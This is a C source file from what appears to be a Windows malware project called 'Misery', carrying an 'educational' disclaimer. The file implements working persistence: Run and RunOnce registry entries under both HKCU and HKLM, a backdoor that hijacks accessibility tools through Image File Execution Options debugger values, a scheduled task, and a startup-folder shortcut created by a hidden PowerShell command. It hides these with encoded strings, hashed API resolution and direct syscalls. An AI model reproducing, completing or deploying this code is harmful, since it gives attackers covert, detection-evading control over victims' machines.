/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "persistence.h"
#include "misery_config.h"
#include "ncrypt/resolver.h"
#include "ncrypt/syscall.h"
#include "ncrypt/strenc.h"
#include <shlobj.h>
#include <stdio.h>
#include <string.h>


typedef LONG  (WINAPI *tRegCreateKeyExA)(
    HKEY, LPCSTR, DWORD, LPSTR, DWORD, REGSAM,
    LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);
typedef LONG  (WINAPI *tRegSetValueExA)(
    HKEY, LPCSTR, DWORD, DWORD, const BYTE*, DWORD);
typedef LONG  (WINAPI *tRegCloseKey)(HKEY);
typedef DWORD (WINAPI *tGetModuleFileNameA)(HMODULE, LPSTR, DWORD);
typedef BOOL  (WINAPI *tCreateProcessA)(
    LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES,
    BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
typedef DWORD (WINAPI *tWaitForSingleObject)(HANDLE, DWORD);
typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);

/* shell32 */
typedef HRESULT (WINAPI *tSHGetFolderPathA)(HWND, int, HANDLE, DWORD, LPSTR);


#define PS_PICK(hash, sysc_fn, type) \
    (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                           : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))

static FARPROC PsResolveReg(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_ADVAPI32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}

static FARPROC PsResolveK32(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}

static int g_persistence_last_error = 0;


static const BYTE ps_hkrun[] = { 0xF4, 0x74, 0x84, 0x0C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x76, 0xAB, 0x3B, 0xD5, 0x54, 0xB1, 0x37, 0xC1, 0x4F, 0x9E, 0x0F, 0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x48, 0x9E, 0x1B, 0xD2, 0x49, 0xB0, 0x3D, 0xC9, 0x4F, 0x94, 0x3D, 0xD5, 0x48, 0xAB, 0x37, 0xC9, 0x67, 0x90, 0x2D, 0xC9 };
static const BYTE ps_hkrunonce[] = { 0xF4, 0x74, 0x84, 0x0C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x76, 0xAB, 0x3B, 0xD5, 0x54, 0xB1, 0x37, 0xC1, 0x4F, 0x9E, 0x0F, 0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x48, 0x9E, 0x1B, 0xD2, 0x49, 0xB0, 0x3D, 0xC9, 0x4F, 0x94, 0x3D, 0xD5, 0x48, 0xAB, 0x37, 0xC9, 0x67, 0x90, 0x2D, 0xC9, 0x74, 0xAC, 0x3B, 0xC2 };
static const BYTE ps_valname[] = { 0xF0, 0x52, 0xAC, 0x3C, 0xC8, 0x4C, 0xB1, 0x0B, 0xC2, 0x58, 0xB7, 0x2A, 0xCE, 0x4F, 0xBB, 0x0D, 0xD7, 0x5F, 0xA3, 0x2C, 0xC2 };
static const BYTE ps_valonce[] = { 0xF0, 0x52, 0xAC, 0x3C, 0xC8, 0x4C, 0xB1, 0x0D, 0xD7, 0x5F, 0xA3, 0x2C, 0xC2, 0x78, 0xAA, 0x3D, 0xC4, 0x50 };
static const BYTE ps_ifeo_fmt[] = { 0xF4, 0x74, 0x84, 0x0C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x76, 0xAB, 0x3B, 0xD5, 0x54, 0xB1, 0x37, 0xC1, 0x4F, 0x9E, 0x0F, 0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x48, 0xE2, 0x16, 0xF3, 0x67, 0x81, 0x2D, 0xD5, 0x49, 0xA7, 0x36, 0xD3, 0x6D, 0xA7, 0x2A, 0xD4, 0x52, 0xAD, 0x36, 0xFB, 0x72, 0xAF, 0x39, 0xC0, 0x5E, 0xE2, 0x1E, 0xCE, 0x57, 0xA7, 0x78, 0xE2, 0x43, 0xA7, 0x3B, 0xD2, 0x4F, 0xAB, 0x37, 0xC9, 0x1B, 0x8D, 0x28, 0xD3, 0x52, 0xAD, 0x36, 0xD4, 0x67, 0xE7, 0x2B };
static const BYTE ps_debugger[] = { 0xE3, 0x5E, 0xA0, 0x2D, 0xC0, 0x5C, 0xA7, 0x2A };
static const BYTE ps_at0[] = { 0xD4, 0x5E, 0xB6, 0x30, 0xC4, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE ps_at1[] = { 0xCA, 0x5A, 0xA5, 0x36, 0xCE, 0x5D, 0xBB, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE ps_at2[] = { 0xC9, 0x5A, 0xB0, 0x2A, 0xC6, 0x4F, 0xAD, 0x2A, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE ps_at3[] = { 0xC8, 0x48, 0xA9, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE ps_at4[] = { 0xD2, 0x4F, 0xAB, 0x34, 0xCA, 0x5A, 0xAC, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE ps_at5[] = { 0xC3, 0x52, 0xB1, 0x28, 0xCB, 0x5A, 0xBB, 0x2B, 0xD0, 0x52, 0xB6, 0x3B, 0xCF, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE ps_at6[] = { 0xC6, 0x4F, 0xA0, 0x2A, 0xC8, 0x50, 0xA7, 0x2A, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE ps_schtasks[] = { 0xD4, 0x58, 0xAA, 0x2C, 0xC6, 0x48, 0xA9, 0x2B, 0x87, 0x14, 0xA1, 0x2A, 0xC2, 0x5A, 0xB6, 0x3D, 0x87, 0x14, 0xA4, 0x78, 0x88, 0x4F, 0xAC, 0x78, 0x85, 0x76, 0xAB, 0x3B, 0xD5, 0x54, 0xB1, 0x37, 0xC1, 0x4F, 0x87, 0x3C, 0xC0, 0x5E, 0x97, 0x28, 0xC3, 0x5A, 0xB6, 0x3D, 0xF3, 0x5A, 0xB1, 0x33, 0x85, 0x1B, 0xED, 0x2C, 0xD5, 0x1B, 0xE0, 0x7D, 0xD4, 0x58, 0xE2, 0x17, 0xE9, 0x77, 0x8D, 0x1F, 0xE8, 0x75, 0xE2, 0x77, 0xD5, 0x4E, 0xE2, 0x0B, 0xFE, 0x68, 0x96, 0x1D, 0xEA, 0x1B, 0xED, 0x2A, 0xCB, 0x1B, 0x8A, 0x11, 0xE0, 0x73, 0x87, 0x0B, 0xF3 };
static const BYTE ps_pscmd[] = { 0xD7, 0x54, 0xB5, 0x3D, 0xD5, 0x48, 0xAA, 0x3D, 0xCB, 0x57, 0xE2, 0x75, 0xE4, 0x54, 0xAF, 0x35, 0xC6, 0x55, 0xA6, 0x78, 0x85, 0x1F, 0x95, 0x0B, 0x87, 0x06, 0xE2, 0x16, 0xC2, 0x4C, 0xEF, 0x17, 0xC5, 0x51, 0xA7, 0x3B, 0xD3, 0x1B, 0xEF, 0x1B, 0xC8, 0x56, 0x8D, 0x3A, 0xCD, 0x5E, 0xA1, 0x2C, 0x87, 0x6C, 0x91, 0x3B, 0xD5, 0x52, 0xB2, 0x2C, 0x89, 0x68, 0xAA, 0x3D, 0xCB, 0x57, 0xF9, 0x78, 0x83, 0x68, 0x81, 0x78, 0x9A, 0x1B, 0xE6, 0x0F, 0xF4, 0x15, 0x81, 0x2A, 0xC2, 0x5A, 0xB6, 0x3D, 0xF4, 0x53, 0xAD, 0x2A, 0xD3, 0x58, 0xB7, 0x2C, 0x8F, 0x1C, 0xE7, 0x2B, 0x80, 0x12, 0xF9, 0x78, 0x83, 0x68, 0x81, 0x76, 0xF3, 0x5A, 0xB0, 0x3F, 0xC2, 0x4F, 0x92, 0x39, 0xD3, 0x53, 0xE2, 0x65, 0x87, 0x1C, 0xE7, 0x2B, 0x80, 0x00, 0xE2, 0x7C, 0xF4, 0x78, 0xEC, 0x0F, 0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x68, 0xB6, 0x21, 0xCB, 0x5E, 0xE2, 0x65, 0x87, 0x0B, 0xF9, 0x78, 0x83, 0x68, 0x81, 0x76, 0xE3, 0x5E, 0xB1, 0x3B, 0xD5, 0x52, 0xB2, 0x2C, 0xCE, 0x54, 0xAC, 0x78, 0x9A, 0x1B, 0xE5, 0x0F, 0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x48, 0xE2, 0x0B, 0xC2, 0x49, 0xB4, 0x31, 0xC4, 0x5E, 0xE2, 0x10, 0xC8, 0x48, 0xB6, 0x7F, 0x9C, 0x1B, 0xE6, 0x0B, 0xE4, 0x15, 0x91, 0x39, 0xD1, 0x5E, 0xEA, 0x71, 0x85 };
static const BYTE ps_lnkfmt[] = { 0x82, 0x48, 0x9E, 0x0F, 0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x48, 0x91, 0x3D, 0xD5, 0x4D, 0xAB, 0x3B, 0xC2, 0x73, 0xAD, 0x2B, 0xD3, 0x15, 0xAE, 0x36, 0xCC };


bool PersistenceInstallRegistry(void) {
    tGetModuleFileNameA pGetModFn  = (tGetModuleFileNameA)(void *)PsResolveK32(H_FN_GETMODULEFILENAMEA);
    tRegCreateKeyExA    pRegCreate = (tRegCreateKeyExA)(void *)PsResolveReg(H_FN_REGCREATEKEYEXA);
    tRegSetValueExA     pRegSet    = (tRegSetValueExA)(void *)PsResolveReg(H_FN_REGSETVALUEEXA);
    tRegCloseKey        pRegClose  = (tRegCloseKey)(void *)PsResolveReg(H_FN_REGCLOSEKEY);

    if (!pGetModFn || !pRegCreate || !pRegSet || !pRegClose) {
        MiseryLog(MISERY_LOG_WARN, "PersistenceInstallRegistry: Failed to resolve functions");
        return false;
    }

    char exePath[MAX_PATH];
    pGetModFn(NULL, exePath, MAX_PATH);

    HKEY hk = NULL;
    DWORD dwDisp;
    char rp[64];
    char vn[32];

    MiseryLog(MISERY_LOG_INFO, "PersistenceInstallRegistry: Installing registry persistence");

    SeDec(rp, ps_hkrun, sizeof(ps_hkrun));
    SeDec(vn, ps_valname, sizeof(ps_valname));
    if (pRegCreate(HKEY_CURRENT_USER, rp,
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, &dwDisp) == ERROR_SUCCESS) {
        pRegSet(hk, vn, 0, REG_SZ,
                (BYTE*)exePath, strlen(exePath) + 1);
        pRegClose(hk);
        MiseryLog(MISERY_LOG_INFO, "PersistenceInstallRegistry: HKCU Run installed");
    }

    if (pRegCreate(HKEY_LOCAL_MACHINE, rp,
        0, NULL, 0, KEY_SET_VALUE | KEY_WOW64_64KEY, NULL, &hk, &dwDisp) == ERROR_SUCCESS) {
        pRegSet(hk, vn, 0, REG_SZ,
                (BYTE*)exePath, strlen(exePath) + 1);
        pRegClose(hk);
        MiseryLog(MISERY_LOG_INFO, "PersistenceInstallRegistry: HKLM Run installed");
    }
    SecureZeroMemory(rp, sizeof(rp));
    SecureZeroMemory(vn, sizeof(vn));

    SeDec(rp, ps_hkrunonce, sizeof(ps_hkrunonce));
    SeDec(vn, ps_valonce, sizeof(ps_valonce));
    if (pRegCreate(HKEY_CURRENT_USER, rp,
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, &dwDisp) == ERROR_SUCCESS) {
        pRegSet(hk, vn, 0, REG_SZ,
                (BYTE*)exePath, strlen(exePath) + 1);
        pRegClose(hk);
        MiseryLog(MISERY_LOG_INFO, "PersistenceInstallRegistry: RunOnce installed");
    }
    SecureZeroMemory(rp, sizeof(rp));
    SecureZeroMemory(vn, sizeof(vn));

    return true;
}


bool PersistenceInstallAccessibilityBackdoor(void) {
    tGetModuleFileNameA pGetModFn  = (tGetModuleFileNameA)(void *)PsResolveK32(H_FN_GETMODULEFILENAMEA);
    tRegCreateKeyExA    pRegCreate = (tRegCreateKeyExA)(void *)PsResolveReg(H_FN_REGCREATEKEYEXA);
    tRegSetValueExA     pRegSet    = (tRegSetValueExA)(void *)PsResolveReg(H_FN_REGSETVALUEEXA);
    tRegCloseKey        pRegClose  = (tRegCloseKey)(void *)PsResolveReg(H_FN_REGCLOSEKEY);

    if (!pGetModFn || !pRegCreate || !pRegSet || !pRegClose) {
        MiseryLog(MISERY_LOG_WARN, "PersistenceInstallAccessibilityBackdoor: Failed to resolve functions");
        return false;
    }

    char exePath[MAX_PATH];
    pGetModFn(NULL, exePath, MAX_PATH);

    static const struct { const BYTE *enc; BYTE len; } accessTools[] = {
        { ps_at0, sizeof(ps_at0) },
        { ps_at1, sizeof(ps_at1) },
        { ps_at2, sizeof(ps_at2) },
        { ps_at3, sizeof(ps_at3) },
        { ps_at4, sizeof(ps_at4) },
        { ps_at5, sizeof(ps_at5) },
        { ps_at6, sizeof(ps_at6) },
    };

    char ifeo_fmt[80];
    SeDec(ifeo_fmt, ps_ifeo_fmt, sizeof(ps_ifeo_fmt));

    char dbg[16];
    SeDec(dbg, ps_debugger, sizeof(ps_debugger));

    MiseryLog(MISERY_LOG_INFO, "PersistenceInstallAccessibilityBackdoor: Installing accessibility backdoors");

    for (int i = 0; i < (int)(sizeof(accessTools) / sizeof(accessTools[0])); i++) {
        char toolName[32];
        SeDec(toolName, accessTools[i].enc, accessTools[i].len);

        char regPath[MAX_PATH];
        snprintf(regPath, sizeof(regPath), ifeo_fmt, toolName);

        HKEY hk = NULL;
        DWORD dwDisp;
        if (pRegCreate(HKEY_LOCAL_MACHINE, regPath, 0, NULL, 0,
                       KEY_SET_VALUE, NULL, &hk, &dwDisp) == ERROR_SUCCESS) {
            pRegSet(hk, dbg, 0, REG_SZ,
                    (BYTE*)exePath, strlen(exePath) + 1);
            pRegClose(hk);
            MiseryLog(MISERY_LOG_INFO, "PersistenceInstallAccessibilityBackdoor: Patched [%s]", toolName);
        }
        SecureZeroMemory(toolName, sizeof(toolName));
        SecureZeroMemory(regPath, sizeof(regPath));
    }

    SecureZeroMemory(ifeo_fmt, sizeof(ifeo_fmt));
    SecureZeroMemory(dbg, sizeof(dbg));
    return true;
}


bool PersistenceInstallScheduledTask(void) {
    tGetModuleFileNameA    pGetModFn = (tGetModuleFileNameA)(void *)PsResolveK32(H_FN_GETMODULEFILENAMEA);
    tCreateProcessA        pCreateP  = (tCreateProcessA)(void *)PsResolveK32(H_FN_CREATEPROCESSA);
    tWaitForSingleObject   pWait     = (tWaitForSingleObject)(void *)PsResolveK32(H_FN_WAITFORSINGLEOBJECT);
    tNtClose               pClose    = PS_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pGetModFn || !pCreateP || !pWait || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "PersistenceInstallScheduledTask: Failed to resolve functions");
        return false;
    }

    char exePath[MAX_PATH];
    pGetModFn(NULL, exePath, MAX_PATH);

    MiseryLog(MISERY_LOG_INFO, "PersistenceInstallScheduledTask: Creating scheduled task");

    char tmpl[128];
    SeDec(tmpl, ps_schtasks, sizeof(ps_schtasks));

    char taskCmd[2048];
    snprintf(taskCmd, sizeof(taskCmd), tmpl, exePath);
    SecureZeroMemory(tmpl, sizeof(tmpl));

    STARTUPINFOA si = {0};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {0};

    if (pCreateP(NULL, taskCmd, NULL, NULL, FALSE,
                 CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        pWait(pi.hProcess, 5000);
        pClose(pi.hProcess);
        pClose(pi.hThread);
        MiseryLog(MISERY_LOG_INFO, "PersistenceInstallScheduledTask: Scheduled task created");
    } else {
        g_persistence_last_error = GetLastError();
        MiseryLog(MISERY_LOG_WARN, "PersistenceInstallScheduledTask: Failed to create task (err: %d)",
                  g_persistence_last_error);
    }
    SecureZeroMemory(taskCmd, sizeof(taskCmd));

    return true;
}


bool PersistenceInstallStartupFolder(void) {
    tGetModuleFileNameA    pGetModFn   = (tGetModuleFileNameA)(void *)PsResolveK32(H_FN_GETMODULEFILENAMEA);
    tSHGetFolderPathA      pShGetPath  = (tSHGetFolderPathA)(void *)RslrResolve(H_MOD_SHELL32, H_FN_SHGETFOLDERPATHA);
    tCreateProcessA        pCreateP    = (tCreateProcessA)(void *)PsResolveK32(H_FN_CREATEPROCESSA);
    tWaitForSingleObject   pWait       = (tWaitForSingleObject)(void *)PsResolveK32(H_FN_WAITFORSINGLEOBJECT);
    tNtClose               pClose      = PS_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pGetModFn || !pShGetPath || !pCreateP || !pWait || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "PersistenceInstallStartupFolder: Failed to resolve functions");
        return false;
    }

    char exePath[MAX_PATH];
    pGetModFn(NULL, exePath, MAX_PATH);

    char startupPath[MAX_PATH];
    if (pShGetPath(NULL, CSIDL_STARTUP, NULL, 0, startupPath) != S_OK) {
        MiseryLog(MISERY_LOG_WARN, "PersistenceInstallStartupFolder: Failed to get startup folder");
        return false;
    }

    char lnkFmt[32];
    SeDec(lnkFmt, ps_lnkfmt, sizeof(ps_lnkfmt));
    char linkPath[MAX_PATH * 2];
    snprintf(linkPath, sizeof(linkPath), lnkFmt, startupPath);
    SecureZeroMemory(lnkFmt, sizeof(lnkFmt));

    char psTmpl[256];
    SeDec(psTmpl, ps_pscmd, sizeof(ps_pscmd));
    char psCmd[4096];
    snprintf(psCmd, sizeof(psCmd), psTmpl, linkPath, exePath);
    SecureZeroMemory(psTmpl, sizeof(psTmpl));

    STARTUPINFOA si = {0};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {0};

    if (pCreateP(NULL, psCmd, NULL, NULL, FALSE,
                 CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        pWait(pi.hProcess, 5000);
        pClose(pi.hProcess);
        pClose(pi.hThread);
        MiseryLog(MISERY_LOG_INFO, "PersistenceInstallStartupFolder: Startup shortcut created");
    } else {
        g_persistence_last_error = GetLastError();
        MiseryLog(MISERY_LOG_WARN, "PersistenceInstallStartupFolder: Failed (err: %d)",
                  g_persistence_last_error);
    }
    SecureZeroMemory(psCmd, sizeof(psCmd));

    return true;
}


bool PersistenceInstallAll(void) {
    MiseryLog(MISERY_LOG_INFO, "PersistenceInstallAll: Installing all persistence mechanisms");

    bool success = true;
    success &= PersistenceInstallRegistry();
    success &= PersistenceInstallAccessibilityBackdoor();
    success &= PersistenceInstallScheduledTask();
    success &= PersistenceInstallStartupFolder();

    MiseryLog(MISERY_LOG_INFO, "PersistenceInstallAll: Persistence installation %s",
        success ? "COMPLETE" : "PARTIAL");

    return success;
}
